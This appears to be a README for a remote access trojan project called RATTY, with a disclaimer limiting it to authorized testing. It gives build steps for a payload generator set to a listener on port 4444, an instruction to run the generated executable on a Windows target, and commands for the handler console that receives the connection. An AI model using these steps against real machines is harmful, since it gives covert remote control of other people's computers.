# :rat: RATTY :cheese:
[Remote Access Trojan Thank-You]
## About
The rats are growing hungry in the Winter blizzards and thirsty in the Summar heat-waves. Beware, they just might be in your walls, gathering, foraging, populating... :cheese::rat:

## ⚠️Responsible Usage Notice
This project is intended for educational and authorized security testing purposes only.
Unauthorized use of this program against systems you do not own or have explicit permission
to test is strictly prohibited and may be illegal. Always obtain proper authorization before
running any form of penetration testing or exploitation activity. The creator assumes no
liability for misuse or damage caused by improper or unlawful use of this software.

## Prepare RATTY :rat:
```bash
mkdir build; cd build
cmake ../ && make ratgen
cd bin
./ratgen -l 127.0.0.1 -p 4444
```
To activate RATTY, simply execute the exe on a Windows Target via:
```powershell
.\ratty.exe
```

## Prepare RATTY Handler :computer:
```bash
mkdir build; cd build
mkdir ratconsole; cd ratconsole
cmake ../../src/handler && make ratconsole
```
To use the Handler:
For Windows users
```powershell
.\ratconsole.exe -l 127.0.0.1 -p 4444
```
For Linux users
```powershell
./ratconsole -l 127.0.0.1 -p 4444
```